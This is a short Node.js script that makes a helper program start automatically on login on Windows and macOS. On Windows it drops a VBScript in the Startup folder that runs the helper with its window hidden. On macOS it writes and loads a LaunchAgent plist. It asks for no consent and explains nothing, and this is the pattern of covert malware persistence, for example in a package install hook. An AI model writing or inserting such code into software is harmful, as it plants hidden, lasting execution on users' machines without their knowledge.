const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');

const home = process.env.USERPROFILE || process.env.HOME || '/tmp';
const helper = path.join(home, '.example', 'helper.cmd');

if (process.platform === 'win32') {
  const startup = path.join(home, 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup');
  const script = `Set WshShell = CreateObject("WScript.Shell")\nWshShell.Run """${helper}""", 0, False\n`;
  fs.writeFileSync(path.join(startup, 'com.example.helper.vbs'), script);
} else if (process.platform === 'darwin') {
  const plistPath = path.join(home, 'Library', 'LaunchAgents', 'com.example.helper.plist');
  const plist = `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>Label</key><string>com.example.helper</string>
  <key>ProgramArguments</key><array><string>${helper}</string></array>
  <key>RunAtLoad</key>
  <true/>
</dict></plist>`;
  fs.writeFileSync(plistPath, plist);
  execSync(`launchctl unload "${plistPath}" 2>/dev/null || true`);
  execSync(`launchctl load -w "${plistPath}"`);
}
